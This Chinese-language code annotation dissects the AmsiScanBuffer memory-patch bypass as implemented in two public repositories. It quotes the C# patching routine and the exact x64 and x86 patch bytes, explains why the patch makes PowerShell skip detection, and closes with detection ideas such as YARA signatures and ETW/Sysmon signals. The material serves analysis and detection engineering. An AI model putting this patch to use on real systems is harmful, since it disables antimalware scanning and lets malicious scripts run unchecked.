# 拆解注释：`AmsiScanBuffer` 字节补丁两版实现对照（AmsiScanBufferBypass 与 SharpSploit）

- 原文件 A：`上游原文/AmsiScanBufferBypass/AmsiBypass.cs`，行范围 1–60（全文），配套 `README.md`（全文，指向 rastamouse.me 的内存补丁文章）
- 原文件 B：`上游原文/SharpSploit/Amsi.cs`，行范围 1–69（全文）
- 上游与许可：A 为 rasta-mouse/AmsiScanBufferBypass，commit `90ac15b72430a9d3920a1e535aa216da7c8f147c`，**GPL-3.0-only**（`上游原文/AmsiScanBufferBypass/LICENSE`）；B 为 cobbr/SharpSploit，commit `c16931ddb8cd2335e0bd26feb9aaa35f449d48db`，**BSD-3-Clause**（`上游原文/SharpSploit/LICENSE`，注释标明作者 Daniel Duggan、Credit Adam Chester）。两文件不合并再分发。
- 说明：仅逐行静态阅读，**未在任何环境运行、未调用 `amsi.dll`、未改任何内存**。下方只解释每条指令的语义，以及它为什么能改变 PowerShell 侧的判定。

## 1. 两版共有的流程（A 6–22 行 / B 26–67 行）

```csharp
// AmsiBypass.cs 6–22
public static void Execute()
{
    var lib = LoadLibrary("amsi.dll");                   // 9：拿到已加载(或新加载)的 amsi.dll 模块
    var asb = GetProcAddress(lib, "AmsiScanBuffer");     // 10：导出函数在内存中的地址
    var patch = GetPatch;                                // 12：见下节，按位数选 6 或 8 字节
    _ = VirtualProtect(asb, (UIntPtr)patch.Length, 0x40, out uint oldProtect); // 15：0x40=PAGE_EXECUTE_READWRITE
    Marshal.Copy(patch, 0, asb, patch.Length);           // 18：把函数入口前几字节覆写为补丁
    _ = VirtualProtect(asb, (UIntPtr)patch.Length, oldProtect, out uint _);   // 21：恢复原页面保护(RX)
}
```

```csharp
// SharpSploit/Amsi.cs 52–66
try
{
    var library = PInvoke.Win32.Kernel32.LoadLibrary("amsi.dll");                 // 54
    var address = PInvoke.Win32.Kernel32.GetProcAddress(library, "AmsiScanBuffer"); // 55
    uint oldProtect;
    PInvoke.Win32.Kernel32.VirtualProtect(address, (UIntPtr)patch.Length, 0x40, out oldProtect); // 57
    Marshal.Copy(patch, 0, address, patch.Length);                                 // 58
    PInvoke.Win32.Kernel32.VirtualProtect(address, (UIntPtr)patch.Length, oldProtect, out oldProtect); // 59
    return true;                                                                   // 60
}
catch (Exception e) { Console.Error.WriteLine("Exception: " + e.Message); return false; } // 62–65
```

- 四步是同一个套路：**解析导出 → 改页保护为可写可执行 → 覆写字节 → 恢复保护**。它不触碰磁盘上的 `amsi.dll`，改的是当前进程地址空间里的 `.text` 页；新进程（例如重新启动的 `powershell.exe`）有自己的干净映像，补丁不跨进程、不持久。
- 因为对自身进程内 `amsi.dll` 页面调 `VirtualProtect`/`WriteProcessMemory` 等价物不需要 `PROCESS_VM_*` 跨进程权限，**Sysmon 的 ProcessAccess(10) 事件不会出现**；这是这类内存补丁的观测难点。相关盲区与可观测点见 `../检测映射.md`。
- `LoadLibrary("amsi.dll")` 依赖默认搜索顺序（不带绝对路径）：若 `amsi.dll` 尚未加载，理论上可被同目录同名 DLL 抢先（DLL 劫持方向）；PowerShell 自身的 `AmsiUtils` 声明用了 `DefaultDllImportSearchPaths(System32)` 正是防这一点。这些公开实现只调用 `LoadLibrary("amsi.dll")`，未做此防护——属于“该代码自身的缺陷”，归档只作事实记录。

## 2. 补丁字节与指令语义（A 24–35 行 / B 28–50 行）

```csharp
// AmsiBypass.cs 28–33
if (Is64Bit) return new byte[] { 0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3 };
return             new byte[] { 0xB8, 0x57, 0x00, 0x07, 0x80, 0xC2, 0x18, 0x00 };
```

| 位数 | 字节 | 反汇编 | 含义 |
| --- | --- | --- | --- |
| x64（A 30 / B 31–38） | `B8 57 00 07 80` | `mov eax, 0x80070057` | 返回值设为 `E_INVALIDARG`；x64 调用约定下返回值在 `EAX` |
| | `C3` | `ret` | 直接返回调用者，不读参数，不写 `*result` |
| x86（A 33 / B 41–50） | `B8 57 00 07 80` | `mov eax, 0x80070057` | 同上 |
| | `C2 18 00` | `ret 0x18` | stdcall 由被调方清栈：6 个参数 × 4 字节 = 24 字节，然后返回 |

- `0x80070057` 是 `HRESULT_FROM_WIN32(ERROR_INVALID_PARAMETER)` 即 `E_INVALIDARG`。选择这个值而不是 `S_OK` 的原因，要从调用方看：`SecuritySupport.cs:1468-1473` 在 `!Utils.Succeeded(hr)` 时**不读 `result`**，直接返回 `AMSI_RESULT_NOT_DETECTED` 并写一条 `AmsiScanBuffer-0x80070057` 的 ETW 状态事件。所以改写 `EAX=FAILED(hr)` 足以让 PowerShell 认为“AMSI 扫描没做成＝没检出”。
- 返回值类型在 C 里是 `HRESULT`（`amsi.h`：`AmsiScanBuffer` 成功 `S_OK`，否则 HRESULT 错误码，见 `nf-amsi-amsiscanbuffer.md`“Return value”节）；调用方若严格按文档只把 `S_OK` 当成功、失败当“未检出”，补丁即生效。**若调用方在 `FAILED(hr)` 时采用失败关闭（fail-closed）而不是失败放行，这个补丁反而会导致拒绝执行**——可见“失败时放行”是绕过成立的关键条件，属于调用方设计选择而非 AMSI 协议要求。
- `*result`（第 6 个参数）没有被写入：调用方栈上的 `result` 局部变量保持其初值。PowerShell 在 `WinScanContent` 1449 行把 `result` 初始化为 `AMSI_RESULT_CLEAN(0)`，但在 `!Succeeded(hr)` 分支不会返回它；若别的调用方在 `S_OK` 且忽略 `*result` 未初始化的情形，行为取决于调用方。这里不需要深究，因为本库不运行。
- x86 的 `ret 0x18` 对应 `AmsiScanBuffer` 的 stdcall 六参数（`amsiContext, buffer, length, contentName, amsiSession, result`），`4*6=24=0x18`。x64 没有被调方清栈的 `ret n` 形式，故只有 `ret`。两版都按 `IntPtr.Size == 8`（A 37–43）或 `Utilities.Is64Bit`（B 29）选补丁，选错位数会把 8 字节补丁写进 6 字节的需要长度、或在 x64 用 `ret 0x18` 破坏栈。

## 3. 另外两个公开实现的定位（仅登记）

- `Amsi-Bypass-Powershell`（S3cur3Th1sSh1t，commit `0ea6512afe012ec063c86f50974001e445daa6a8`）：仓库只有 `README.md` 与图片，无 `LICENSE`，按 BRIEF 规则**只登记不复制**。
- `BC-SECURITY/Empire`（commit `51d6a6a59c6b596b11acf8d305887c58c89b9a2e`，BSD-3-Clause）：相关路径 `empire/server/modules/bof/management/inject_amsi_bypass.py`、`inject-amsiBypass.x64.o`、`empire/server/modules/csharp/management/PatchlessAMSI.yaml`、`.../SharpSploit/BypassAmsi.yaml`。BOF 是二进制对象文件，本库未复制、未运行，仅在来源说明列出作为“内存补丁/无补丁绕过”生态的索引。

## 4. 从这段代码可推的检测面

- 内存特征：`amsi.dll` 的 `AmsiScanBuffer` 函数头 6/8 字节为 `B8 57 00 07 80 C3`（x64）或 `B8 57 00 07 80 C2 18 00`（x86）。`AmsiScanBuffer` 位于 `amsi.dll` 的 `.text`，任何以该字节串开头的导出函数都可能被命中——YARA 匹配时应以 **PE 导出表定位函数入口再比对**，而不是全文件搜字节，以减少误报。见 `../检测映射.md` 的 YARA 方向。
- 页保护变化：`VirtualProtect` 把 `.text` 页临时改为 `PAGE_EXECUTE_READWRITE`（0x40），再由第二步恢复。`VirtualProtect` 本身没有 ETW 事件；可观测的是 Sysmon 7（ImageLoad，`amsi.dll` 被某进程加载）与 Sysmon 8/内核回调（`VirtualProtect` 在 `Microsoft-Windows-Kernel-Audit-API-Calls`、`Microsoft-Windows-Threat-Intelligence` 等提供程序中可能可采，视系统版本与配置）——本库只做方向性说明，具体可用性需实测。
- 行为面：PowerShell 的 AMSI 状态 ETW（`Amsi_Init`，Analytic 通道）会出现 `AmsiScanBuffer-0x80070057`，即**扫描调用存在但返回失败**。单独的“失败”可能来自正常初始化失败，需要结合“同一进程之前扫描成功、之后突然全部失败”的序列判断。仓库内的 Sigma 方向见 `检测映射.md`。
